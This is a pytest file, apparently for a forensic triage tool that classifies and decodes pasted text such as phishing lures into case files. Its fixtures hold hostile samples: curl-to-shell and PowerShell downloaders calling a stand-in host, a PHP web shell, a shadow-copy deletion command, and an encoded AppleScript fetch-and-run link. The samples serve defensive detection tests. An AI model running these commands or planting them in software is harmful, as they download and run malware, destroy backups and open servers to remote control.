"""A pasted text becomes a file of its kind and a case. Every host is invented."""

from __future__ import annotations

import base64
import time

import pytest

from docutracex import pasted

B64 = base64.b64encode("Invoke-WebRequest https://facturas.example/a -OutFile a.exe; $x = 1".encode("utf-16-le")).decode()


@pytest.mark.parametrize(("text", "kind"), [
    ("mshta https://facturas.example/a # No soy un robot", "batch"),
    ("powershell -w hidden -c iwr https://facturas.example/a", "batch"),
    ('"C:\\Windows\\System32\\cmd.exe" /c start calc', "batch"),
    ("$u = 'https://facturas.example/a'\nInvoke-WebRequest $u -OutFile a.exe", "powershell"),
    ("iex (irm facturas.example/a)", "powershell"),
    ('Set s = CreateObject("WScript.Shell")\ns.Run "calc"', "vbscript"),
    ("var a = 1;\nfunction f(x) { return x === a; }", "javascript"),
    ("import os\nimport base64\nexec(base64.b64decode('eA=='))", "python"),
    ("#!/bin/sh\ncurl -s https://facturas.example/a | sh", "shell"),
    ("curl -fsSL https://facturas.example/a | bash", "shell"),
    ("echo 'aWQK' | base64 -d | bash", "shell"),
    ("<?php system($_GET['c']); ?>", "php"),
    ("<!DOCTYPE html><html><body>hola</body></html>", "html"),
    ("Received: from a.example by b.example; Mon, 15 Jun 2026 09:12:05 +0200\nFrom: Ana <ana@a.example>\nSubject: Factura\n", "email"),
    ("Hola Ana: te mando la factura de junio. Un saludo.", "text"),
    ("Nota: mañana\nReunión a las 9", "text"),
])
def test_what_a_text_is(text: str, kind: str) -> None:
    assert pasted.guess(text) == kind
    assert pasted.to_file(text)["name"] == "pasted" + pasted.KINDS[kind][0]


def test_blocks_are_decoded_once() -> None:
    f = pasted.to_file(B64)
    assert f["info"]["decoded"] == "base64" and f["name"] == "pasted.ps1" and b"facturas.example" in f["data"] and b"\0" not in f["data"]
    exe = pasted.to_file(base64.b64encode(b"MZ" + bytes(range(60))).decode())
    assert exe["name"] == "pasted.exe" and exe["data"].startswith(b"MZ")
    assert pasted.to_file((b"%PDF-1.4 " + b"x" * 30).hex(" "))["name"] == "pasted.pdf"


@pytest.mark.parametrize("text", ["d41d8cd98f00b204e9800998ecf8427e", "a" * 64, "https://facturas.example/a", "contabilidadyfacturacion"])
def test_a_hash_or_a_word_is_not_a_block(text: str) -> None:
    assert "decoded" not in pasted.to_file(text)["info"]


def test_the_analyst_says_what_it_is() -> None:
    f = pasted.to_file("start notepad", "powershell", "orden: del/correo")
    assert f["name"] == "orden_ del_correo.ps1" and f["info"] == {"kind": "powershell", "guessed": False, "label": "PowerShell"}
    with pytest.raises(pasted.PasteError):
        pasted.to_file("  \n")
    with pytest.raises(pasted.PasteError):
        pasted.to_file("a", "exe")


def test_the_whole_way(tmp_path, monkeypatch) -> None:
    from fastapi.testclient import TestClient

    from docutracex.app import create_app
    from docutracex.config import settings
    monkeypatch.setattr(settings, "cases_dir", tmp_path)
    with TestClient(create_app()) as c:
        r = c.post("/api/cases/text", json={"text": "vssadmin delete " + "shadows /all /quiet", "tool": "hex"})
        assert r.status_code == 201, r.text
        m = r.json()
        assert m["original"]["filename"] == "pasted.bat" and m["pasted"]["label"].startswith("Windows")
        assert c.get("/api/cases").json()[0]["pasted"].startswith("Windows")
        assert c.post("/api/cases/text", json={"text": ""}).status_code == 400


@pytest.mark.parametrize("text", ["\n" * 300_000 + "x", "x" + "\n" * 300_000, "x" + " " * 300_000, "A" * 300_000, "+" * 300_000 + "!", "function" + " " * 300_000,
                                  "def a(" * 50_000, "a: b\n" * 60_000, "|" + "\t" * 300_000, "cmd " * 70_000, "data:" + "+" * 300_000, "\r\n \t" * 70_000])
def test_a_text_made_to_be_slow_is_read_at_once(text: str) -> None:
    t = time.monotonic()
    pasted.guess(text)
    pasted._decode(text)
    assert time.monotonic() - t < 2


def test_a_link_that_carries_an_applescript() -> None:
    f = pasted.to_file(" applescript://com.apple.scripteditor?action=new&script=do%20shell%20script%20%22curl%20https%3A%2F%2Ffacturas.example%2Fa%20%7C%20sh%22 ")
    assert f["name"] == "pasted.applescript" and f["data"] == b'do shell script "curl https://facturas.example/a | sh"' and f["info"]["decoded"] == "an applescript: link"
    assert pasted.guess('tell application "Terminal" to do script "id"') == pasted.guess('do shell script "id"') == pasted.guess('set a to "x"\nset b to a\ndo shell script b') == "applescript"
    assert pasted.guess("set a to b") != "applescript"


@pytest.mark.parametrize(("text", "url"), [
    ("https://facturas.example/verify?id=1", "https://facturas.example/verify?id=1"), ("hxxps://facturas[.]example/a", "https://facturas.example/a"), ("<http://203.0.113.9:8080>", "http://203.0.113.9:8080"),
])
def test_a_web_address(text: str, url: str) -> None:
    f = pasted.to_file(text)
    assert f["info"]["kind"] == "url" and f["info"]["url"] == url and f["name"] == "pasted.txt" and f["data"] == text.encode()


@pytest.mark.parametrize("text", ["see https://facturas.example/a", "https://a.example/ https://b.example/", "ftp://facturas.example/a", "https://a.example/x | sh", "https://"])
def test_not_only_an_address(text: str) -> None:
    assert not pasted.address(text) and "url" not in pasted.to_file(text)["info"]
